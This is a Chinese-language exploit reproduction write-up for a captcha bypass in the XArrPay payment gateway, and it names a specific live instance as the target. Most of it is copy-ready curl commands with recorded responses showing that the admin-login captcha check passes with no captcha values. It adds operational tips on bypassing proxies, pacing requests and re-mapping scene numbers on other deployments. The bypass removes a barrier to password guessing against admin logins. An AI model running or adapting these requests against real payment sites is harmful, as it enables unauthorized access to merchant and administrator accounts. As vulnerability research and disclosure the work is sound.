# XArrPay /api/captcha/valid 零参数验证码绕过（scene=9 = ADMIN_LOGIN）

## 前置条件
- 目标为 XArrPay 系易支付网关（本实例 xrpay.xymzf.cn，TencentEdgeOne 前置）
- 零账号 / 零 Cookie / 零 Authorization
- **必须直连**：`curl -sk --noproxy '*'`（走平台 mitm 代理会改写响应 → 假阴性/假阳性均不可信）
- `Content-Type: application/json`，body 为 JSON
- 串行间隔 ≥1.3s，只打点值，不做区间枚举

## 指纹与背景
- 站点 `/api/config` 自报 `captcha_code_num=4`，且管理端登录无 TOTP
- `/api/captcha/gen` 有场景白名单；`/api/captcha/valid` 校验端与签发端策略不一致
- `/api/captcha/valid` 的三个可观测档：
  - `{"code":200,"message":"验证成功"}` —— 直接放行
  - `{"code":502,"message":"请输入验证码"}` —— 该 scene 真的需要码
  - `/api/captcha/gen` 的 `{"code":502,"message":"验证场景未找到"}` —— 签发端不认该 scene

## 复现（三发定生死）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H='https://<xarrpay-host>'

# ① 主判据：ADMIN_LOGIN 场景，零 captcha_id / 零 captcha_code
curl -sk --noproxy '*' -m 15 -A "$UA" -X POST "$H/api/captcha/valid" \
  -H 'Content-Type: application/json' -d '{"scenes":9}'
# → HTTP 200, 62B
# {"code":200,"message":"验证成功","data":{},"redirect":""}

# ② 阴性对照：scene=7 确实要求验证码（证明 scenes 被真实消费）
curl -sk --noproxy '*' -m 15 -A "$UA" -X POST "$H/api/captcha/valid" \
  -H 'Content-Type: application/json' -d '{"scenes":7}'
# → HTTP 200, 68B
# {"code":502,"message":"请输入验证码","data":{},"redirect":""}

# ③ 签发端反差：gen 对 scene=9（以及 7）一律「验证场景未找到」
curl -sk --noproxy '*' -m 15 -A "$UA" -X POST "$H/api/captcha/gen" \
  -H 'Content-Type: application/json' -d '{"scenes":9}'
# → HTTP 200, 71B
# {"code":502,"message":"验证场景未找到","data":{},"redirect":""}
```

## 判据（缺一不可）
1. `{"scenes":9}` 在零 `captcha_id` / 零 `captcha_code` / 零 Cookie 时返回 200 且 `message=验证成功`
2. 同路径 `{"scenes":7}` 返回 502「请输入验证码」——证明 `scenes` 参数被真实消费、响应不是 catch-all
3. `gen` 端点对 7/9 都拒绝 —— 排除「签发端与校验端共用同一个桩实现」的解释
4. 复打稳定；本实例 scene=19 / 23 / 24 / 33 与 9 同档（既有基线），三条证据方向一致

## 影响判定
`scene=9` 对应管理端登录（ADMIN_LOGIN）。该场景零参数据返回「验证成功」= 管理后台登录的人机校验闸门失效；
任何人对管理端登录入口做在线口令验证时，无需通过验证码防护（仍受站点其他频控/账号锁定约束）。

**边界（如实）**：本次未取得管理端真实挂载点（`admin_path` 为安装期自填），故未实登成功，
仅坐实「验证码层可被零成本无条件绕过」这一前置条件，未主张后台权限。

## 证伪条件
若 `{"scenes":9}` 在零 `captcha_id` / `captcha_code` 时返回「请输入验证码」或非 200，则本结论不成立。
本轮该现象未出现，且与既有 scene=19/23/24/33 基线一致。

## 常见失败原因
1. **走了代理** → 响应被改写，结论全部不可信；必须 `--noproxy '*'`
2. 缺 `Content-Type: application/json` 或 body 非 JSON → 落参数错误分支，被误读为「已修复」
3. 不同版本/白标的 scene 号不同 → 先用 `/api/config` 或前端 bundle 重新确认 scene 表，不要照抄 9
4. 目标已修 → 所有 scene 一律返回「请输入验证码」

## 流量说明
全程 `curl --noproxy '*'` 直连，未经 mitmproxy 录制，故无流量库引用；原始响应见本文各节。